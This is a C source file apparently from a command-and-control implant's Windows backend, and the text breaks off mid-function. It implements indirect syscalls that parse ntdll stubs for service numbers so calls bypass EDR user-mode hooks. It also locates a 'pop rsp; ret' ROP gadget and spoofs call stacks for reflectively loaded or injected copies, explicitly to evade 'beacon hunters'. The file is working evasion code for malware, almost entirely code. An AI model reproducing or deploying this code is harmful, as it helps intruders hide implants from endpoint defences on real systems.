/*
 * syscall.c — indirect native calls for the Windows backend.
 *
 * EDR hooks sit on the user-mode ntdll stubs, so calling Nt* directly still
 * lands in the hook. This module reads each stub's service number and enters
 * the kernel at that same stub's `syscall; ret` instruction with the caller's
 * arguments, so the syscall instruction and return address both map to the
 * export. When a stub is hooked (its prelude no longer matches), each helper
 * falls back to the corresponding Win32 entry point.
 *
 * Service numbers are build-specific, so nothing here is hard-coded: a stub
 * whose first eight bytes are `4c 8b d1 b8 <u32>` is trusted for its SSN.
 */

#define WIN32_LEAN_AND_MEAN

#include "platform.h"

#include "api.h"
#include "api_hash.h"
#include "ndll.h"
#include "pe_export.h"
#include "stackspoof.h"

#include <windows.h>

#include <stdatomic.h>
#include <stddef.h>
#include <stdint.h>

/* Image base symbol the PE linker provides; VirtualQuery on it reports whether
 * this module's pages are still backed by a file. A PICO has no PE image base,
 * so its zeroed placeholder keeps the disk-backed check false. */
#if defined(C2_AGENT_PICO)
IMAGE_DOS_HEADER __ImageBase;
#else
extern IMAGE_DOS_HEADER __ImageBase;
#endif

#if defined(_M_X64) || defined(__x86_64__)
extern uint32_t c2_nt_invoke(uint32_t ssn, void *gadget, const uint64_t *args,
                             uint32_t nargs);
#endif

typedef struct {
  USHORT Length;
  USHORT MaximumLength;
  PWSTR Buffer;
} c2_unicode_string;

typedef struct {
  ULONG Length;
  HANDLE RootDirectory;
  c2_unicode_string *ObjectName;
  ULONG Attributes;
  PVOID SecurityDescriptor;
  PVOID SecurityQualityOfService;
} c2_object_attributes;

typedef LONG(NTAPI *c2_rtl_path_status_fn)(PCWSTR, c2_unicode_string *, PWSTR *,
                                           PVOID);
typedef BOOLEAN(NTAPI *c2_rtl_path_fn)(PCWSTR, c2_unicode_string *, PWSTR *,
                                       PVOID);
typedef void(NTAPI *c2_rtl_free_fn)(c2_unicode_string *);

static c2_rtl_path_status_fn g_rtl_path_status;
static c2_rtl_path_fn g_rtl_path;
static c2_rtl_free_fn g_rtl_free;

enum {
  C2_NT_ALLOC,
  C2_NT_PROTECT,
  C2_NT_FREE,
  C2_NT_DELAY,
  C2_NT_QUERY,
  C2_NT_CREATE,
  C2_NT_DELETE,
  C2_NT_QUERY_ATTR,
  C2_NT_READ,
  C2_NT_WRITE,
  C2_NT_CLOSE,
  C2_NT_FLUSH_ICACHE,
  C2_NT_SYSTEM_TIME,
  C2_NT_SET_INFO,
  C2_NT_QUERY_INFO,
  C2_NT_WAIT,
  C2_NT_QUERY_DIR,
  C2_NT_CREATE_THREAD,
  C2_NT_GET_CONTEXT,
  C2_NT_SET_CONTEXT,
  C2_NT_RESUME_THREAD,
  C2_NT_TERMINATE_THREAD,
  C2_NT_OPEN_TOKEN,
  C2_NT_QUERY_TOKEN,
  C2_NT_DEVICE_IO_CONTROL,
  C2_NT_CANCEL_IO_EX,
  C2_NT_COUNT,
};

static const uint32_t g_hashes[C2_NT_COUNT] = {
    C2_HASH_NTALLOCATEVIRTUALMEMORY,
    C2_HASH_NTPROTECTVIRTUALMEMORY,
    C2_HASH_NTFREEVIRTUALMEMORY,
    C2_HASH_NTDELAYEXECUTION,
    C2_HASH_NTQUERYINFORMATIONPROCESS,
    C2_HASH_NTCREATEFILE,
    C2_HASH_NTDELETEFILE,
    C2_HASH_NTQUERYATTRIBUTESFILE,
    C2_HASH_NTREADFILE,
    C2_HASH_NTWRITEFILE,
    C2_HASH_NTCLOSE,
    C2_HASH_NTFLUSHINSTRUCTIONCACHE,
    C2_HASH_NTQUERYSYSTEMTIME,
    C2_HASH_NTSETINFORMATIONFILE,
    C2_HASH_NTQUERYINFORMATIONFILE,
    C2_HASH_NTWAITFORSINGLEOBJECT,
    C2_HASH_NTQUERYDIRECTORYFILE,
    C2_HASH_NTCREATETHREADEX,
    C2_HASH_NTGETCONTEXTTHREAD,
    C2_HASH_NTSETCONTEXTTHREAD,
    C2_HASH_NTRESUMETHREAD,
    C2_HASH_NTTERMINATETHREAD,
    C2_HASH_NTOPENPROCESSTOKEN,
    C2_HASH_NTQUERYINFORMATIONTOKEN,
    C2_HASH_NTDEVICEIOCONTROLFILE,
    C2_HASH_NTCANCELIOFILEEX,
};

static uint32_t g_ssn[C2_NT_COUNT];
static int g_have[C2_NT_COUNT];
static uint8_t *g_stub[C2_NT_COUNT];
static atomic_int g_state;         /* 0 uninitialised, 1 resolving, 2 done */
static atomic_int g_restore_state; /* 0 uninitialised, 1 resolving, 2 done */
static void *g_restore_gadget;

static uint32_t load_le32(const uint8_t *p) {
  return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
         ((uint32_t)p[3] << 24);
}

/* A clean x64 Nt stub is `mov r10, rcx; mov eax, imm32; syscall; ret`, with
 * optional test/jne instructions before syscall on Windows 10. A hook replaces
 * the prelude, so its immediate is not the service number. The returned
 * address is the stub's own syscall instruction: entering the kernel there
 * leaves the caller's return address inside the export that implements the
 * call, so a stack walk matches the syscall to its function. */
static int parse_nt_stub(const uint8_t *p, size_t len, uint32_t *out,
                         uint8_t **stub) {
  if (p == NULL || len < 40)
    return -1;
  for (int off = 0; off <= 12; off++) {
    if ((size_t)off + 4 > len)
      break;
    if (p[off] != 0x4c || p[off + 1] != 0x8b || p[off + 2] != 0xd1 ||
        p[off + 3] != 0xb8)
      continue;
    for (int sys = off + 8; sys <= off + 24; sys++) {
      if ((size_t)sys + 3 > len)
        break;
      if (p[sys] == 0x0f && p[sys + 1] == 0x05 && p[sys + 2] == 0xc3) {
        if (out != NULL)
          *out = load_le32(p + off + 4);
        if (stub != NULL)
          *stub = (uint8_t *)p + sys;
        return 0;
      }
    }
    return -1;
  }
  return -1;
}

static size_t stub_bytes_in_image(void *ntdll, const uint8_t *p) {
  if (ntdll == NULL || p == NULL)
    return 0;
  size_t image_size = c2_pe_image_size(ntdll);
  uintptr_t image = (uintptr_t)ntdll;
  uintptr_t addr = (uintptr_t)p;
  if (image_size == 0 || addr < image || addr - image >= image_size)
    return 0;
  return image_size - (size_t)(addr - image);
}

static int read_ssn(void *ntdll, uint32_t hash, uint32_t *out, uint8_t **stub) {
  const uint8_t *p = (const uint8_t *)c2_win_module_symbol_hash(ntdll, hash, 0);
  size_t len = stub_bytes_in_image(ntdll, p);
  if (len < 40)
    return -1;
  return parse_nt_stub(p, len, out, stub);
}

#if (defined(_M_X64) || defined(__x86_64__)) &&                                \
    defined(C2_AGENT_STACKSPOOF) && C2_AGENT_STACKSPOOF
/* Whether a module's image pages still come from its file. A module loaded
 * from memory has no file behind its pages, and a return address into it
 * resolves to no module on disk for the tools that classify stack frames. */
static int image_backed_from_disk(void *module) {
  MEMORY_BASIC_INFORMATION mbi;
  if (module == NULL || c2_wa.virtual_query == NULL)
    return 0;
  if (c2_wa.virtual_query(module, &mbi, sizeof(mbi)) == 0)
    return 0;
  return mbi.Type == MEM_IMAGE;
}
#endif

/* Locate a byte pattern in an executable section of a loaded PE image. */
static void *find_exec_pattern(void *module, const uint8_t *pattern,
                               size_t pattern_len) {
  if (module == NULL || pattern == NULL || pattern_len == 0)
    return NULL;
  const uint8_t *image = (const uint8_t *)module;
  size_t image_size = c2_pe_image_size(module);
  if (image_size == 0)
    return NULL;
  const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)image;
  if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0)
    return NULL;
  size_t nt_off = (size_t)dos->e_lfanew;
  if (nt_off > image_size || image_size - nt_off < sizeof(IMAGE_NT_HEADERS))
    return NULL;
  const IMAGE_NT_HEADERS *nt = (const IMAGE_NT_HEADERS *)(image + nt_off);
  if (nt->Signature != IMAGE_NT_SIGNATURE)
    return NULL;
  size_t sections_off = nt_off + offsetof(IMAGE_NT_HEADERS, OptionalHeader) +
                        (size_t)nt->FileHeader.SizeOfOptionalHeader;
  size_t count = nt->FileHeader.NumberOfSections;
  if (sections_off > image_size ||
      count > (image_size - sections_off) / sizeof(IMAGE_SECTION_HEADER))
    return NULL;
  const IMAGE_SECTION_HEADER *sections =
      (const IMAGE_SECTION_HEADER *)(image + sections_off);
  for (size_t i = 0; i < count; i++) {
    if ((sections[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) == 0)
      continue;
    size_t va = (size_t)sections[i].VirtualAddress;
    size_t len = (size_t)sections[i].Misc.VirtualSize;
    if (len == 0)
      len = (size_t)sections[i].SizeOfRawData;
    if (va > image_size || len > image_size - va || len < pattern_len)
      continue;
    const uint8_t *p = image + va;
    for (size_t j = 0; j + pattern_len <= len; j++) {
      if (memcmp(p + j, pattern, pattern_len) == 0)
        return (void *)(p + j);
    }
  }
  return NULL;
}

int c2_win_syscall_init(void) {
  int s = atomic_load_explicit(&g_state, memory_order_acquire);
  if (s == 2)
    return 0;
  int expected = 0;
  if (!atomic_compare_exchange_strong_explicit(
          &g_state, &expected, 1, memory_order_acq_rel, memory_order_acquire)) {
    while ((s = atomic_load_explicit(&g_state, memory_order_acquire)) == 1)
      ;
    return s == 2 ? 0 : -1;
  }

  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  if (ntdll != NULL) {
    g_rtl_path_status = (c2_rtl_path_status_fn)c2_win_module_symbol_hash(
        ntdll, C2_HASH_RTLDOSPATHNAMETONTPATHNAME_U_WITHSTATUS, 0);
    g_rtl_path = (c2_rtl_path_fn)c2_win_module_symbol_hash(
        ntdll, C2_HASH_RTLDOSPATHNAMETONTPATHNAME_U, 0);
    g_rtl_free = (c2_rtl_free_fn)c2_win_module_symbol_hash(
        ntdll, C2_HASH_RTLFREEUNICODESTRING, 0);
    for (int i = 0; i < C2_NT_COUNT; i++)
      g_have[i] = read_ssn(ntdll, g_hashes[i], &g_ssn[i], &g_stub[i]) == 0;
  }
  atomic_store_explicit(&g_state, 2, memory_order_release);
  return 0;
}

void *c2_win_syscall_restore_gadget(void) {
  static const uint8_t pattern[] = {0x5c, 0xc3}; /* pop rsp; ret */
  int s = atomic_load_explicit(&g_restore_state, memory_order_acquire);
  if (s == 2)
    return g_restore_gadget;
  int expected = 0;
  if (!atomic_compare_exchange_strong_explicit(&g_restore_state, &expected, 1,
                                               memory_order_acq_rel,
                                               memory_order_acquire)) {
    while ((s = atomic_load_explicit(&g_restore_state, memory_order_acquire)) ==
           1)
      ;
    return s == 2 ? g_restore_gadget : NULL;
  }
  g_restore_gadget = find_exec_pattern(
      c2_win_module_find_hash(C2_HASH_MOD_NTDLL), pattern, sizeof(pattern));
  if (g_restore_gadget == NULL) {
    g_restore_gadget =
        find_exec_pattern(c2_win_module_find_hash(C2_HASH_MOD_KERNEL32),
                          pattern, sizeof(pattern));
  }
  atomic_store_explicit(&g_restore_state, 2, memory_order_release);
  return g_restore_gadget;
}

int c2_win_syscall_lookup(uint32_t hash, uint32_t *ssn, void **rip) {
  if (hash == 0 || ssn == NULL || rip == NULL)
    return -1;
  *ssn = 0;
  *rip = NULL;
  if (c2_win_syscall_init() != 0)
    return -1;
  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  if (ntdll == NULL)
    return -1;
  uint32_t number = 0;
  uint8_t *stub = NULL;
  if (read_ssn(ntdll, hash, &number, &stub) != 0 || stub == NULL)
    return -1;
  *ssn = number;
  *rip = stub;
  return 0;
}

int c2_win_syscall_ready(void) {
  for (int i = 0; i < C2_NT_COUNT; i++) {
    /* Windows implements NtQuerySystemTime in user mode over KUSER_SHARED_DATA,
     * so that export has no SSN to read. Its wrapper falls back to Win32. */
    if (i == C2_NT_SYSTEM_TIME)
      continue;
    if (!g_have[i])
      return 0;
  }
  return 1;
}

static uint32_t invoke(int which, const uint64_t *args, uint32_t nargs) {
  if (which < 0 || which >= C2_NT_COUNT || !g_have[which] ||
      g_stub[which] == NULL)
    return 0xc0000001u; /* STATUS_UNSUCCESSFUL */
#if defined(_M_X64) || defined(__x86_64__)
  uint8_t *gadget = g_stub[which];
#if defined(C2_AGENT_STACKSPOOF) && C2_AGENT_STACKSPOOF
  /* The desync frame exists to replace a return address into memory with no
   * file behind it. When this image came from disk, the real return address
   * already resolves to an image-backed frame, so the synthetic ROP frames only
   * add a jmp-gadget pivot that beacon hunters flag by signature. Spoofing is
   * therefore limited to the reflectively loaded and injected forms. */
  if (!image_backed_from_disk(&__ImageBase)) {
    c2_spoof_call call;
    uint32_t status = 0xc0000001u;
    call.ssn = g_ssn[which];
    call.gadget = gadget;
    call.args = args;
    call.nargs = nargs;
    if (c2_stackspoof_invoke(&call, &status))
      return status;
  }
#endif
  return c2_nt_invoke(g_ssn[which], gadget, args, nargs);
#else
  (void)args;
  (void)nargs;
  return 0xc0000001u;
#endif
}

void *c2_win_alloc(void *preferred, size_t size, uint32_t protect) {
  if (g_have[C2_NT_ALLOC] && g_stub[C2_NT_ALLOC] != NULL) {
    void *base = preferred;
    SIZE_T region = size;
    uint64_t args[6] = {
        (uint64_t)(uintptr_t)(HANDLE)-1, (uint64_t)(uintptr_t)&base, 0,
        (uint64_t)(uintptr_t)&region,    MEM_COMMIT | MEM_RESERVE,   protect,
    };
    uint32_t st = invoke(C2_NT_ALLOC, args, 6);
    if (st == 0)
      return base;
    if (preferred != NULL)
      return NULL; /* the caller retries without a preferred base */
  }
  return c2_wa.virtual_alloc(preferred, size, MEM_COMMIT | MEM_RESERVE,
                             protect);
}

int c2_win_protect(void *base, size_t size, uint32_t protect, DWORD *old) {
  if (g_have[C2_NT_PROTECT] && g_stub[C2_NT_PROTECT] != NULL) {
    void *addr = base;
    SIZE_T region = size;
    uint32_t previous = 0;
    uint64_t args[5] = {
        (uint64_t)(uintptr_t)(HANDLE)-1, (uint64_t)(uintptr_t)&addr,
        (uint64_t)(uintptr_t)&region,    protect,
        (uint64_t)(uintptr_t)&previous,
    };
    uint32_t st = invoke(C2_NT_PROTECT, args, 5);
    if (old != NULL)
      *old = previous;
    return st == 0 ? 1 : 0;
  }
  DWORD previous = 0;
  BOOL ok = c2_wa.virtual_protect(base, size, protect, &previous);
  if (old != NULL)
    *old = previous;
  return ok ? 1 : 0;
}

int c2_win_free(void *base) {
  if (g_have[C2_NT_FREE] && g_stub[C2_NT_FREE] != NULL) {
    void *addr = base;
    SIZE_T region = 0; /* MEM_RELEASE requires zero */
    uint64_t args[4] = {
        (uint64_t)(uintptr_t)(HANDLE)-1,
        (uint64_t)(uintptr_t)&addr,
        (uint64_t)(uintptr_t)&region,
        MEM_RELEASE,
    };
    return invoke(C2_NT_FREE, args, 4) == 0 ? 1 : 0;
  }
  return c2_wa.virtual_free(base, 0, MEM_RELEASE) ? 1 : 0;
}

void c2_win_sleep_ms(uint32_t ms) {
  if (g_have[C2_NT_DELAY] && g_stub[C2_NT_DELAY] != NULL) {
    int64_t interval = -(int64_t)ms * 10000;
    uint64_t args[2] = {0, (uint64_t)(uintptr_t)&interval};
    if (invoke(C2_NT_DELAY, args, 2) == 0)
      return;
  }
  c2_wa.sleep((DWORD)ms);
}

int c2_win_query_process_basic(void *info, uint32_t len, uint32_t *returned) {
  if (g_have[C2_NT_QUERY] && g_stub[C2_NT_QUERY] != NULL) {
    uint64_t args[5] = {
        (uint64_t)(uintptr_t)(HANDLE)-1, 0, (uint64_t)(uintptr_t)info, len,
        (uint64_t)(uintptr_t)returned,
    };
    uint32_t st = invoke(C2_NT_QUERY, args, 5);
    return st == 0 ? 0 : -1;
  }
  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  typedef LONG(NTAPI * query_fn)(HANDLE, ULONG, PVOID, ULONG, PULONG);
  query_fn query = ntdll != NULL
                       ? (query_fn)c2_win_module_symbol_hash(
                             ntdll, C2_HASH_NTQUERYINFORMATIONPROCESS, 0)
                       : NULL;
  if (query == NULL)
    return -1;
  return query((HANDLE)-1, 0, info, len, (PULONG)returned) == 0 ? 0 : -1;
}

/* ------------------------------------------------------------------------- */
/* File, time and wait wrappers                                               */
/* ------------------------------------------------------------------------- */

typedef union {
  LONG status;
  void *pointer;
} c2_io_status_word;

typedef struct {
  c2_io_status_word status;
  uintptr_t information;
} c2_io_status;

typedef struct {
  LARGE_INTEGER allocation_size;
  LARGE_INTEGER end_of_file;
  ULONG number_of_links;
  BOOLEAN delete_pending;
  BOOLEAN directory;
} c2_file_standard_information;

typedef struct {
  LARGE_INTEGER current_byte_offset;
} c2_file_position_information;

enum {
  C2_FILE_STANDARD_INFORMATION_CLASS = 5,
  C2_FILE_POSITION_INFORMATION_CLASS = 14,
};

#define C2_STATUS_END_OF_FILE 0xc0000011u
#define C2_STATUS_TIMEOUT 0x00000102u

static int query_file(HANDLE file, void *info, uint32_t len, uint32_t cls) {
  if (!g_have[C2_NT_QUERY_INFO] || g_stub[C2_NT_QUERY_INFO] == NULL)
    return -1;
  c2_io_status ios;
  uint64_t args[5] = {
      (uint64_t)(uintptr_t)file,
      (uint64_t)(uintptr_t)&ios,
      (uint64_t)(uintptr_t)info,
      len,
      cls,
  };
  return invoke(C2_NT_QUERY_INFO, args, 5) == 0 ? 0 : -1;
}

static int set_file(HANDLE file, void *info, uint32_t len, uint32_t cls) {
  if (!g_have[C2_NT_SET_INFO] || g_stub[C2_NT_SET_INFO] == NULL)
    return -1;
  c2_io_status ios;
  uint64_t args[5] = {
      (uint64_t)(uintptr_t)file,
      (uint64_t)(uintptr_t)&ios,
      (uint64_t)(uintptr_t)info,
      len,
      cls,
  };
  return invoke(C2_NT_SET_INFO, args, 5) == 0 ? 0 : -1;
}

BOOL c2_win_read_file(HANDLE file, LPVOID buf, DWORD to_read, LPDWORD read,
                      LPOVERLAPPED overlapped) {
  if (overlapped != NULL)
    return c2_wa.read_file(file, buf, to_read, read, overlapped);
  DWORD local = 0;
  if (read == NULL)
    read = &local;
  if (to_read == 0) {
    *read = 0;
    return TRUE;
  }
  if (g_have[C2_NT_READ] && g_stub[C2_NT_READ] != NULL) {
    c2_io_status ios;
    uint64_t args[9] = {
        (uint64_t)(uintptr_t)file, 0,       0, 0, (uint64_t)(uintptr_t)&ios,
        (uint64_t)(uintptr_t)buf,  to_read, 0, 0,
    };
    uint32_t st = invoke(C2_NT_READ, args, 9);
    if (st == 0 || st == C2_STATUS_END_OF_FILE) {
      *read = st == C2_STATUS_END_OF_FILE ? 0 : (DWORD)ios.information;
      return TRUE;
    }
    return FALSE;
  }
  return c2_wa.read_file(file, buf, to_read, read, overlapped);
}

BOOL c2_win_write_file(HANDLE file, LPCVOID buf, DWORD to_write,
                       LPDWORD written, LPOVERLAPPED overlapped) {
  if (overlapped != NULL)
    return c2_wa.write_file(file, buf, to_write, written, overlapped);
  DWORD local = 0;
  if (written == NULL)
    written = &local;
  if (to_write == 0) {
    *written = 0;
    return TRUE;
  }
  if (g_have[C2_NT_WRITE] && g_stub[C2_NT_WRITE] != NULL) {
    c2_io_status ios;
    uint64_t args[9] = {
        (uint64_t)(uintptr_t)file, 0,        0, 0, (uint64_t)(uintptr_t)&ios,
        (uint64_t)(uintptr_t)buf,  to_write, 0, 0,
    };
    uint32_t st = invoke(C2_NT_WRITE, args, 9);
    if (st != 0)
      return FALSE;
    *written = (DWORD)ios.information;
    return TRUE;
  }
  return c2_wa.write_file(file, buf, to_write, written, overlapped);
}

BOOL c2_win_set_file_pointer_ex(HANDLE file, LARGE_INTEGER distance,
                                PLARGE_INTEGER new_pos, DWORD method) {
  if (g_have[C2_NT_SET_INFO] && g_have[C2_NT_QUERY_INFO] &&
      g_stub[C2_NT_SET_INFO] != NULL && g_stub[C2_NT_QUERY_INFO] != NULL) {
    if (method != FILE_BEGIN && method != FILE_CURRENT && method != FILE_END)
      return c2_wa.set_file_pointer_ex(file, distance, new_pos, method);

    LONGLONG base = 0;
    if (method == FILE_CURRENT) {
      c2_file_position_information pos;
      if (query_file(file, &pos, (uint32_t)sizeof(pos),
                     C2_FILE_POSITION_INFORMATION_CLASS) != 0)
        return FALSE;
      base = pos.current_byte_offset.QuadPart;
    } else if (method == FILE_END) {
      c2_file_standard_information si;
      if (query_file(file, &si, (uint32_t)sizeof(si),
                     C2_FILE_STANDARD_INFORMATION_CLASS) != 0)
        return FALSE;
      base = si.end_of_file.QuadPart;
    }

    if ((distance.QuadPart > 0 && base > INT64_MAX - distance.QuadPart) ||
        (distance.QuadPart < 0 && base < INT64_MIN - distance.QuadPart))
      return c2_wa.set_file_pointer_ex(file, distance, new_pos, method);

    c2_file_position_information next;
    next.current_byte_offset.QuadPart = base + distance.QuadPart;
    if (set_file(file, &next, (uint32_t)sizeof(next),
                 C2_FILE_POSITION_INFORMATION_CLASS) != 0)
      return FALSE;
    if (new_pos != NULL)
      new_pos->QuadPart = next.current_byte_offset.QuadPart;
    return TRUE;
  }
  return c2_wa.set_file_pointer_ex(file, distance, new_pos, method);
}

BOOL c2_win_get_file_size_ex(HANDLE file, PLARGE_INTEGER size) {
  if (size == NULL)
    return FALSE;
  if (g_have[C2_NT_QUERY_INFO] && g_stub[C2_NT_QUERY_INFO] != NULL) {
    c2_file_standard_information si;
    if (query_file(file, &si, (uint32_t)sizeof(si),
                   C2_FILE_STANDARD_INFORMATION_CLASS) != 0)
      return FALSE;
    size->QuadPart = si.end_of_file.QuadPart;
    return TRUE;
  }
  return c2_wa.get_file_size_ex(file, size);
}

BOOL c2_win_close_handle(HANDLE handle) {
  if (g_have[C2_NT_CLOSE] && g_stub[C2_NT_CLOSE] != NULL) {
    uint64_t args[1] = {(uint64_t)(uintptr_t)handle};
    return invoke(C2_NT_CLOSE, args, 1) == 0 ? TRUE : FALSE;
  }
  return c2_wa.close_handle(handle);
}

BOOL c2_win_flush_instruction_cache(HANDLE process, PVOID base, SIZE_T size) {
  if (g_have[C2_NT_FLUSH_ICACHE] && g_stub[C2_NT_FLUSH_ICACHE] != NULL) {
    uint64_t args[3] = {
        (uint64_t)(uintptr_t)process,
        (uint64_t)(uintptr_t)base,
        (uint64_t)size,
    };
    return invoke(C2_NT_FLUSH_ICACHE, args, 3) == 0 ? TRUE : FALSE;
  }
  return c2_wa.flush_instruction_cache(process, base, size);
}

void c2_win_get_system_time_as_file_time(LPFILETIME time) {
  if (time == NULL)
    return;
  if (g_have[C2_NT_SYSTEM_TIME] && g_stub[C2_NT_SYSTEM_TIME] != NULL) {
    LARGE_INTEGER now;
    uint64_t args[1] = {(uint64_t)(uintptr_t)&now};
    if (invoke(C2_NT_SYSTEM_TIME, args, 1) == 0) {
      time->dwLowDateTime = (DWORD)now.QuadPart;
      time->dwHighDateTime = (DWORD)((uint64_t)now.QuadPart >> 32);
      return;
    }
  }
  c2_wa.get_system_time_as_file_time(time);
}

DWORD c2_win_wait_for_single_object(HANDLE handle, DWORD milliseconds) {
  if (g_have[C2_NT_WAIT] && g_stub[C2_NT_WAIT] != NULL) {
    LARGE_INTEGER timeout;
    uint64_t timeout_ptr = 0;
    if (milliseconds != INFINITE) {
      timeout.QuadPart = -(LONGLONG)milliseconds * 10000;
      timeout_ptr = (uint64_t)(uintptr_t)&timeout;
    }
    uint64_t args[3] = {
        (uint64_t)(uintptr_t)handle,
        0,
        timeout_ptr,
    };
    uint32_t st = invoke(C2_NT_WAIT, args, 3);
    if (st == 0)
      return WAIT_OBJECT_0;
    if (st == C2_STATUS_TIMEOUT)
      return WAIT_TIMEOUT;
    return WAIT_FAILED;
  }
  return c2_wa.wait_for_single_object(handle, milliseconds);
}

/* ------------------------------------------------------------------------- */
/* Path-based file operations                                                 */
/* ------------------------------------------------------------------------- */

#define C2_OBJ_CASE_INSENSITIVE 0x40u

typedef struct {
  LARGE_INTEGER creation_time;
  LARGE_INTEGER last_access_time;
  LARGE_INTEGER last_write_time;
  LARGE_INTEGER change_time;
  ULONG file_attributes;
} c2_file_basic_information;

static int nt_path(const char *path, c2_unicode_string *name, WCHAR *wide,
                   size_t wide_cap) {
  if (path == NULL || name == NULL || g_rtl_free == NULL ||
      (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return -1;
  int n = c2_wa.multi_byte_to_wide_char(CP_ACP, 0, path, -1, NULL, 0);
  if (n <= 0 || (size_t)n > wide_cap)
    return -1;
  if (c2_wa.multi_byte_to_wide_char(CP_ACP, 0, path, -1, wide, (int)wide_cap) !=
      n)
    return -1;
  memset(name, 0, sizeof(*name));
  if (g_rtl_path_status != NULL) {
    if (g_rtl_path_status(wide, name, NULL, NULL) < 0)
      return -1;
  } else if (!g_rtl_path(wide, name, NULL, NULL)) {
    return -1;
  }
  return 0;
}

static int nt_create_unicode(const c2_unicode_string *path, uint32_t access,
                             uint32_t share, uint32_t disposition,
                             uint32_t options, uint32_t attrs, const void *ea,
                             uint32_t ea_len, HANDLE *out) {
  if (path == NULL || out == NULL || !g_have[C2_NT_CREATE] ||
      g_stub[C2_NT_CREATE] == NULL)
    return -1;
  c2_object_attributes oa = {
      (ULONG)sizeof(oa),       NULL, (c2_unicode_string *)path,
      C2_OBJ_CASE_INSENSITIVE, NULL, NULL};
  c2_io_status ios;
  HANDLE handle = NULL;
  uint64_t args[11] = {
      (uint64_t)(uintptr_t)&handle,
      access,
      (uint64_t)(uintptr_t)&oa,
      (uint64_t)(uintptr_t)&ios,
      0,
      attrs,
      share,
      disposition,
      options,
      (uint64_t)(uintptr_t)ea,
      ea_len,
  };
  uint32_t st = invoke(C2_NT_CREATE, args, 11);
  if (st != 0 || handle == NULL)
    return -1;
  *out = handle;
  return 0;
}

static int nt_create(const char *path, uint32_t access, uint32_t share,
                     uint32_t disposition, uint32_t options, uint32_t attrs,
                     HANDLE *out) {
  c2_unicode_string nt;
  WCHAR wide[1024];
  if (nt_path(path, &nt, wide, sizeof(wide) / sizeof(wide[0])) != 0)
    return -1;
  int rc = nt_create_unicode(&nt, access, share, disposition, options, attrs,
                             NULL, 0, out);
  g_rtl_free(&nt);
  return rc;
}

int c2_win_nt_create_file_device(const WCHAR *path, uint32_t path_chars,
                                 uint32_t access, uint32_t share,
                                 uint32_t disposition, uint32_t options,
                                 const void *ea, uint32_t ea_len, HANDLE *out) {
  if (path == NULL || path_chars == 0 || path_chars > 0x7ffeu || out == NULL)
    return -1;
  c2_unicode_string nt;
  nt.Length = (USHORT)(path_chars * sizeof(WCHAR));
  nt.MaximumLength = (USHORT)((path_chars + 1) * sizeof(WCHAR));
  nt.Buffer = (PWSTR)path;
  return nt_create_unicode(&nt, access, share, disposition, options, 0, ea,
                           ea_len, out);
}

uint32_t c2_win_nt_device_io_control(HANDLE file, HANDLE event, void *iosb,
                                     uint32_t code, void *in, uint32_t in_len,
                                     void *out, uint32_t out_len) {
  if (!g_have[C2_NT_DEVICE_IO_CONTROL] ||
      g_stub[C2_NT_DEVICE_IO_CONTROL] == NULL)
    return 0xc0000001u;
  uint64_t args[10] = {
      (uint64_t)(uintptr_t)file,
      (uint64_t)(uintptr_t)event,
      0,
      0,
      (uint64_t)(uintptr_t)iosb,
      code,
      (uint64_t)(uintptr_t)in,
      in_len,
      (uint64_t)(uintptr_t)out,
      out_len,
  };
  return invoke(C2_NT_DEVICE_IO_CONTROL, args, 10);
}

uint32_t c2_win_nt_cancel_io_ex(HANDLE file, void *iosb, void *cancel_iosb) {
  if (!g_have[C2_NT_CANCEL_IO_EX] || g_stub[C2_NT_CANCEL_IO_EX] == NULL)
    return 0xc0000001u;
  uint64_t args[3] = {
      (uint64_t)(uintptr_t)file,
      (uint64_t)(uintptr_t)iosb,
      (uint64_t)(uintptr_t)cancel_iosb,
  };
  return invoke(C2_NT_CANCEL_IO_EX, args, 3);
}

HANDLE c2_win_create_file_a(LPCSTR name, DWORD access, DWORD share,
                            LPSECURITY_ATTRIBUTES security, DWORD disposition,
                            DWORD flags, HANDLE template_file) {
  /* Unsupported Win32 features keep the object-manager conversion honest. */
  if (name == NULL || security != NULL || template_file != NULL ||
      (flags &
       (0x40000000u /* OVERLAPPED */ | 0x01000000u /* POSIX */ |
        0x00040000u /* OPEN_REQUIRING_OPLOCK */ |
        0x00800000u /* SESSION_AWARE */ | 0x00100000u /* SQOS/no-recall */)))
    return c2_wa.create_file_a(name, access, share, security, disposition,
                               flags, template_file);
  if (!g_have[C2_NT_CREATE] || g_stub[C2_NT_CREATE] == NULL ||
      g_rtl_free == NULL || (g_rtl_path == NULL && g_rtl_path_status == NULL))
    return c2_wa.create_file_a(name, access, share, security, disposition,
                               flags, template_file);

  uint32_t nt_disposition;
  switch (disposition) {
  case CREATE_NEW:
    nt_disposition = 2; /* FILE_CREATE */
    break;
  case CREATE_ALWAYS:
    nt_disposition = 5; /* FILE_OVERWRITE_IF */
    break;
  case OPEN_EXISTING:
    nt_disposition = 1; /* FILE_OPEN */
    break;
  case OPEN_ALWAYS:
    nt_disposition = 3; /* FILE_OPEN_IF */
    break;
  case TRUNCATE_EXISTING:
    nt_disposition = 4; /* FILE_OVERWRITE */
    break;
  default:
    return c2_wa.create_file_a(name, access, share, security, disposition,
                               flags, template_file);
  }

  uint32_t attrs = flags & 0xffffu;
  attrs &= ~(uint32_t)FILE_ATTRIBUTE_NORMAL;
  uint32_t options = 0x20u; /* FILE_SYNCHRONOUS_IO_NONALERT */
  DWORD fallback_access = access;
  access |= SYNCHRONIZE;
  if (flags & FILE_FLAG_BACKUP_SEMANTICS)
    options |= 0x2000u; /* FILE_OPEN_FOR_BACKUP_INTENT */
  else
    options |= 0x40u; /* FILE_NON_DIRECTORY_FILE */
  if (flags & FILE_FLAG_NO_BUFFERING)
    options |= 0x8u; /* FILE_NO_INTERMEDIATE_BUFFERING */
  if (flags & FILE_FLAG_WRITE_THROUGH)
    options |= 0x2u; /* FILE_WRITE_THROUGH */
  if (flags & FILE_FLAG_DELETE_ON_CLOSE) {
    options |= 0x1000u; /* FILE_DELETE_ON_CLOSE */
    access |= DELETE;
  }
  if (flags & FILE_FLAG_SEQUENTIAL_SCAN)
